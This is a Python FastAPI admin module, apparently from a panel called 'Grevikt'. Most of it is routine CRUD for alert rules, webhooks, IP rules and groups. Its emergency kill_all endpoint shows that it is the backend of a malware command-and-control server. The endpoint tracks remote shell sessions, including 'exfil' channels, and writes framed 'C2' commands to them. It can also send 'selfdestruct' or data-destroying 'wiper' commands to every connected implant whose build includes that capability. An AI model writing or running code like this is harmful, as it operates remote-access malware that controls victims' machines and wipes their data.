"""Admin API — alert rules and webhooks."""

import asyncio, ipaddress, json, socket
from urllib.parse import urlparse
from fastapi import HTTPException, Request
from fastapi.responses import JSONResponse

from ... import database as db
from ...audit import log_action
from ...permissions import validate_permissions
from ...state import (
    build_token_to_user, get_request_user_id, revoke_http_auth_token,
)
from ...http_utils import request_json
from ._common import _require_role, router

def _validate_webhook_url(url: str) -> str | None:
    """Return error string if URL is unsafe, else None."""
    try:
        p = urlparse(url)
    except Exception:
        return "Invalid URL"
    if p.scheme not in ("http", "https"):
        return "Webhook URL must use http or https"
    host = p.hostname or ""
    if not host:
        return "Invalid webhook URL: missing host"
    # block private / loopback hostnames
    blocked_hosts = {"localhost", "::1"}
    if host.lower() in blocked_hosts:
        return "Webhook URL must not target localhost"
    try:
        addr = ipaddress.ip_address(host)
        if addr.is_loopback or addr.is_private or addr.is_link_local or addr.is_multicast:
            return "Webhook URL must not target private/loopback addresses"
    except ValueError:
        # hostname — resolve and check
        try:
            infos = socket.getaddrinfo(host, None)
            for info in infos:
                try:
                    addr = ipaddress.ip_address(info[4][0])
                    if addr.is_loopback or addr.is_private or addr.is_link_local:
                        return "Webhook URL resolves to a private address"
                except ValueError:
                    pass
        except OSError:
            pass  # can't resolve — let it fail at send time
    return None



@router.get("/alert-rules")
async def list_alert_rules(request: Request):
    await _require_role(request, "support")
    return await db.get_alert_rules()




@router.post("/alert-rules")
async def create_alert_rule(request: Request):
    await _require_role(request, "admin")
    body = await request_json(request)
    name = (body.get("name") or "").strip()
    event_type = (body.get("event_type") or "").strip()
    if not name or not event_type:
        raise HTTPException(400, "name and event_type required")
    rule = await db.create_alert_rule(
        name=name, event_type=event_type,
        field=(body.get("field") or "").strip() or None,
        operator=(body.get("operator") or "").strip() or None,
        value=(body.get("value") or "").strip() or None,
        webhook_id=body.get("webhook_id") or None,
    )
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_create_alert_rule", {"name": name, "event_type": event_type})
    return rule




@router.patch("/alert-rules/{rule_id}")
async def update_alert_rule(rule_id: str, request: Request):
    await _require_role(request, "admin")
    rule = await db.get_alert_rule(rule_id)
    if not rule:
        raise HTTPException(404, "Rule not found")
    body = await request_json(request)
    updates = {}
    for k in ("name", "event_type", "field", "operator", "value", "webhook_id", "enabled"):
        if k in body:
            updates[k] = body[k] if body[k] is not None else None
    if updates:
        await db.update_alert_rule(rule_id, **updates)
    return await db.get_alert_rule(rule_id)




@router.delete("/alert-rules/{rule_id}")
async def delete_alert_rule(rule_id: str, request: Request):
    await _require_role(request, "admin")
    rule = await db.get_alert_rule(rule_id)
    if not rule:
        raise HTTPException(404, "Rule not found")
    await db.delete_alert_rule(rule_id)
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_delete_alert_rule", {"name": rule.get("name"), "id": rule_id})
    return {"ok": True}




@router.post("/alert-rules/{rule_id}/test")
async def test_alert_rule(rule_id: str, request: Request):
    await _require_role(request, "admin")
    rule = await db.get_alert_rule(rule_id)
    if not rule:
        raise HTTPException(404, "Rule not found")
    rows = await db.get_audit_log(limit=100, action=rule["event_type"])
    matched = None
    from backend.audit import _rule_matches
    for row in rows:
        detail = {}
        try:
            detail = json.loads(row.get("detail_json") or "{}")
        except Exception:
            pass
        if _rule_matches(rule, detail, row.get("user_id", ""), row.get("ip", "") or ""):
            matched = row
            break
    if not matched:
        return {"ok": False, "message": f"No recent '{rule['event_type']}' events matched this rule"}
    from backend.audit import _fire_rule_webhook
    detail = {}
    try:
        detail = json.loads(matched.get("detail_json") or "{}")
    except Exception:
        pass
    asyncio.ensure_future(_fire_rule_webhook(
        rule, matched["action"], matched.get("user_id", ""),
        detail, matched.get("ip", "") or ""))
    return {"ok": True, "message": f"Fired against event from {matched.get('user_id', '?')} at ts={matched.get('created_at')}"}




@router.get("/webhooks")
async def admin_list_webhooks(request: Request):
    await _require_role(request, "support")
    alerts = await db.get_admin_alerts()
    webhooks = [a for a in alerts if a["alert_type"] in ("webhook_discord", "webhook_telegram", "webhook_http")]
    for w in webhooks:
        try:
            w["config"] = json.loads(w["config_json"]) if isinstance(w["config_json"], str) else w["config_json"]
        except Exception:
            w["config"] = {}
    return webhooks


@router.post("/webhooks")
async def admin_create_webhook(request: Request):
    await _require_role(request, "admin")
    body = await request_json(request)
    wtype = body.get("type", "")
    if wtype not in ("webhook_discord", "webhook_telegram", "webhook_http"):
        return JSONResponse({"error": "type must be 'webhook_discord', 'webhook_telegram', or 'webhook_http'"}, 400)
    config = body.get("config", {})
    if wtype == "webhook_discord" and not config.get("url"):
        return JSONResponse({"error": "Discord webhook URL required"}, 400)
    if wtype == "webhook_telegram" and (not config.get("bot_token") or not config.get("chat_id")):
        return JSONResponse({"error": "Telegram bot_token and chat_id required"}, 400)
    if wtype == "webhook_http" and not config.get("url"):
        return JSONResponse({"error": "HTTP webhook URL required"}, 400)

    if wtype in ("webhook_discord", "webhook_http") and config.get("url"):
        err = _validate_webhook_url(config["url"])
        if err:
            return JSONResponse({"error": err}, 400)

    admin_id = get_request_user_id(request)
    aid = await db.create_admin_alert(wtype, json.dumps(config), created_by=admin_id)
    await log_action(admin_id, "admin_webhook_create", {"id": aid, "type": wtype})
    return {"ok": True, "id": aid}




@router.put("/webhooks/{webhook_id}")
async def admin_update_webhook(webhook_id: str, request: Request):
    await _require_role(request, "admin")
    body = await request_json(request)
    config = body.get("config")
    enabled = body.get("enabled")

    if config and config.get("url"):
        err = _validate_webhook_url(config["url"])
        if err:
            return JSONResponse({"error": err}, 400)

    await db.update_admin_alert(webhook_id,
                                 enabled=enabled,
                                 config_json=json.dumps(config) if config else None)

    await log_action(get_request_user_id(request), "admin_webhook_update", {"id": webhook_id})
    return {"ok": True}




@router.delete("/webhooks/{webhook_id}")
async def admin_delete_webhook(webhook_id: str, request: Request):
    await _require_role(request, "admin")
    await db.delete_admin_alert(webhook_id)

    await log_action(get_request_user_id(request), "admin_webhook_delete", {"id": webhook_id})
    return {"ok": True}




@router.post("/webhooks/{webhook_id}/test")
async def admin_test_webhook(webhook_id: str, request: Request):
    await _require_role(request, "admin")
    alerts = await db.get_admin_alerts()
    hook = next((a for a in alerts if a["id"] == webhook_id), None)
    if not hook:
        raise HTTPException(404, "Webhook not found")
    try:
        conf = json.loads(hook["config_json"]) if isinstance(hook["config_json"], str) else hook["config_json"]
    except Exception:
        raise HTTPException(400, "Invalid webhook config")
    from ...webhooks import _send_discord, _send_telegram, _send_http
    import time as _time
    if hook["alert_type"] == "webhook_discord":
        await _send_discord(conf.get("url", ""), "Test Notification",
                            "This is a test from Grevikt admin panel.", 0x5865F2)
    elif hook["alert_type"] == "webhook_telegram":
        await _send_telegram(conf.get("bot_token", ""), conf.get("chat_id", ""),
                              "<b>Test Notification</b>\nThis is a test from Grevikt admin panel.")
    elif hook["alert_type"] == "webhook_http":
        payload = {"event": "test", "title": "Test Notification",
                   "description": "This is a test from Grevikt admin panel.",
                   "timestamp": int(_time.time()), "source": "grevikt"}
        await _send_http(conf.get("url", ""), payload,
                         conf.get("secret", ""), conf.get("headers") or None)
    return {"ok": True}




@router.get("/webhooks/{webhook_id}/log")
async def admin_webhook_log(webhook_id: str, request: Request, limit: int = 20):
    await _require_role(request, "admin")
    alerts = await db.get_admin_alerts()
    if not any(a["id"] == webhook_id for a in alerts):
        raise HTTPException(404, "Webhook not found")
    from ...webhooks import get_delivery_log
    return get_delivery_log(webhook_id, min(limit, 100))




@router.get("/ip-rules")
async def admin_list_ip_rules(request: Request):
    await _require_role(request, "support")
    rules = await db.get_ip_rules()
    for r in rules:
        if r.get("user_id"):
            u = await db.get_user_by_id(r["user_id"])
            r["username"] = u["username"] if u else None
    return rules




@router.post("/ip-rules")
async def admin_create_ip_rule(request: Request):
    await _require_role(request, "admin")
    body = await request_json(request)
    rule_type = body.get("rule_type", "")
    scope = body.get("scope", "global")
    ip_pattern = (body.get("ip_pattern") or "").strip()
    user_id = body.get("user_id")
    note = body.get("note", "")

    if rule_type not in ("allow", "block"):
        return JSONResponse({"error": "rule_type must be 'allow' or 'block'"}, 400)
    if scope not in ("global", "user"):
        return JSONResponse({"error": "scope must be 'global' or 'user'"}, 400)
    if scope == "user" and not user_id:
        return JSONResponse({"error": "user_id required for user-scoped rules"}, 400)
    if not ip_pattern:
        return JSONResponse({"error": "ip_pattern required"}, 400)

    import ipaddress as _ipa
    try:
        if "/" in ip_pattern:
            _ipa.ip_network(ip_pattern, strict=False)
        else:
            _ipa.ip_address(ip_pattern)
    except ValueError:
        return JSONResponse({"error": "Invalid IP address or CIDR"}, 400)


    admin_id = get_request_user_id(request)
    rid = await db.create_ip_rule(rule_type, scope, ip_pattern,
                                   user_id=user_id, note=note, created_by=admin_id)
    await log_action(admin_id, "admin_ip_rule_create",
                     {"id": rid, "rule_type": rule_type, "scope": scope, "ip": ip_pattern})
    from ...ip_filter import invalidate_cache
    invalidate_cache()
    return {"ok": True, "id": rid}




@router.delete("/ip-rules/{rule_id}")
async def admin_delete_ip_rule(rule_id: str, request: Request):
    await _require_role(request, "admin")
    await db.delete_ip_rule(rule_id)

    await log_action(get_request_user_id(request), "admin_ip_rule_delete", {"id": rule_id})
    from ...ip_filter import invalidate_cache
    invalidate_cache()
    return {"ok": True}




@router.get("/groups")
async def admin_list_groups(request: Request):
    await _require_role(request, "support")
    return await db.get_groups()




@router.post("/groups")
async def admin_create_group(request: Request):
    await _require_role(request, "admin")
    body = await request_json(request)
    name = (body.get("name") or "").strip()
    if not name or len(name) < 2 or len(name) > 64:
        return JSONResponse({"error": "Name must be 2-64 characters"}, 400)
    description = body.get("description", "")
    permissions = body.get("permissions", {})
    if permissions:
        errors = validate_permissions(permissions)
        if errors:
            return JSONResponse({"error": "Invalid permissions", "details": errors}, 400)

    admin_id = get_request_user_id(request)
    group = await db.create_group(name, description, permissions, created_by=admin_id)
    await log_action(admin_id, "admin_group_create", {"id": group["id"], "name": name})
    return {"ok": True, "group": group}




@router.put("/groups/{group_id}")
async def admin_update_group(group_id: str, request: Request):
    await _require_role(request, "admin")
    g = await db.get_group(group_id)
    if not g:
        raise HTTPException(404, "Group not found")
    body = await request_json(request)
    name = body.get("name")
    description = body.get("description")
    permissions = body.get("permissions")
    if permissions is not None:
        errors = validate_permissions(permissions)
        if errors:
            return JSONResponse({"error": "Invalid permissions", "details": errors}, 400)
    await db.update_group(group_id, name=name, description=description, permissions=permissions)

    await log_action(get_request_user_id(request), "admin_group_update", {"id": group_id})
    return {"ok": True}




@router.delete("/groups/{group_id}")
async def admin_delete_group(group_id: str, request: Request):
    await _require_role(request, "admin")
    g = await db.get_group(group_id)
    if not g:
        raise HTTPException(404, "Group not found")
    await db.delete_group(group_id)

    await log_action(get_request_user_id(request), "admin_group_delete",
                     {"id": group_id, "name": g["name"]})
    return {"ok": True}




@router.post("/groups/{group_id}/members")
async def admin_add_group_member(group_id: str, request: Request):
    await _require_role(request, "admin")
    g = await db.get_group(group_id)
    if not g:
        raise HTTPException(404, "Group not found")
    body = await request_json(request)
    user_id = body.get("user_id", "")
    if not user_id:
        return JSONResponse({"error": "user_id required"}, 400)
    user = await db.get_user_by_id(user_id)
    if not user:
        raise HTTPException(404, "User not found")

    admin_id = get_request_user_id(request)
    await db.add_group_member(group_id, user_id, added_by=admin_id)
    await log_action(admin_id, "admin_group_add_member",
                     {"group_id": group_id, "user_id": user_id})
    return {"ok": True}




@router.delete("/groups/{group_id}/members/{user_id}")
async def admin_remove_group_member(group_id: str, user_id: str, request: Request):
    await _require_role(request, "admin")
    await db.remove_group_member(group_id, user_id)

    await log_action(get_request_user_id(request), "admin_group_remove_member",
                     {"group_id": group_id, "user_id": user_id})
    return {"ok": True}




@router.get("/geo/{ip}")
async def admin_geo_lookup(ip: str, request: Request):
    await _require_role(request, "support")
    import ipaddress
    try:
        addr = ipaddress.ip_address(ip)
    except ValueError:
        return JSONResponse({"error": "Invalid IP address"}, 400)

    if addr.is_private or addr.is_loopback:
        return {"ip": ip, "geo": None, "note": "Private or loopback address"}

    from ...geolookup import lookup
    geo = await lookup(ip)
    if not geo:
        return {"ip": ip, "geo": None, "note": "Lookup failed or rate limited"}
    return {"ip": ip, "geo": {k: v for k, v in geo.items() if k != "_ts"}}




@router.post("/emergency/kill_all")
async def admin_kill_all(request: Request):
    await _require_role(request, "admin")
    from ...auth import check_password
    from ...state import (
        shell_sessions, close_session, get_request_user_id,
        http_sessions_rev, http_pending_cmds,
        gate_tokens, gate_token_to_id,
    )

    body = await request_json(request)
    password = body.get("password", "")
    mode = body.get("mode", "drop")

    if mode not in ("drop", "selfdestruct", "wipe"):
        return JSONResponse({"error": "mode must be 'drop', 'selfdestruct', or 'wipe'"}, 400)

    admin_id = get_request_user_id(request)
    admin_user = await db.get_user_by_id(admin_id)
    if not admin_user or not check_password(password, admin_user["password_hash"]):
        return JSONResponse({"error": "Invalid password"}, 403)

    session_ids = list(shell_sessions.keys())
    queued = 0
    wiper_sent = 0
    wiper_skipped = 0

    if mode in ("selfdestruct", "wipe"):
        cmd = "selfdestruct" if mode == "selfdestruct" else "wiper"
        for sid in session_ids:
            sess = shell_sessions.get(sid)
            if not sess:
                continue

            if mode == "wipe":
                row = await db.get_session_by_id(sid)
                build_token = (row or {}).get("build_token")
                has_wiper = False
                if build_token:
                    build = await db.get_build_by_token(build_token)
                    if build:
                        try:
                            cfg = json.loads(build.get("config_json", "{}"))
                        except Exception:
                            cfg = {}
                        caps = [c["name"] if isinstance(c, dict) else c for c in cfg.get("capabilities", [])]
                        has_wiper = "wiper" in caps
                if not has_wiper:
                    wiper_skipped += 1
                    continue
                wiper_sent += 1

            via = getattr(sess, "via", "shell")
            cmd_str = cmd
            try:
                if via == "http":
                    raw_sid = http_sessions_rev.get(sid)
                    if raw_sid:
                        prev = http_pending_cmds.get(raw_sid, "")
                        http_pending_cmds[raw_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
                        queued += 1
                elif via == "exfil":
                    payload = f"<<<CMD:{cmd_str}>>>\n".encode()
                    sess.writer.write(payload)
                    await sess.writer.drain()
                    queued += 1
                else:
                    payload = f"\x01C2:{cmd_str}\n".encode()
                    sess.writer.write(payload)
                    await sess.writer.drain()
                    queued += 1
            except Exception:
                pass

    killed = 0
    for sid in session_ids:
        try:
            await close_session(sid)
            killed += 1
        except Exception:
            pass

    gates = await db.get_all_gates()
    gates_revoked = 0
    for g in gates:
        token = g.get("token", "")
        if token:
            gate_tokens.discard(token)
            gate_token_to_id.pop(token, None)
            gates_revoked += 1
        await db.delete_gate(g["id"])

    builds = await db.get_all_builds()
    builds_revoked = 0
    for b in builds:
        token = b.get("build_token")
        if token:
            revoke_http_auth_token(token)
            build_token_to_user.pop(token, None)
            builds_revoked += 1

    await db.insert_audit(admin_id, "emergency_kill_all",
                          json.dumps({"mode": mode, "sessions_killed": killed,
                                      "commands_queued": queued,
                                      "gates_revoked": gates_revoked,
                                      "builds_revoked": builds_revoked,
                                      "wiper_sent": wiper_sent,
                                      "wiper_skipped": wiper_skipped}))

    from ...webhooks import notify_emergency_kill
    admin_user = await db.get_user_by_id(admin_id) if admin_id else None
    asyncio.ensure_future(notify_emergency_kill(
        admin_user["username"] if admin_user else admin_id or "unknown", mode))

    await db.create_admin_notification(
        "security", f"Emergency kill executed ({mode})",
        f"Sessions: {killed}, Gates: {gates_revoked}, Builds: {builds_revoked}",
        "#/admin")

    return {
        "ok": True,
        "mode": mode,
        "sessions_killed": killed,
        "commands_queued": queued,
        "gates_revoked": gates_revoked,
        "builds_revoked": builds_revoked,
        "wiper_sent": wiper_sent,
        "wiper_skipped": wiper_skipped,
    }


# ── Password Policy ──
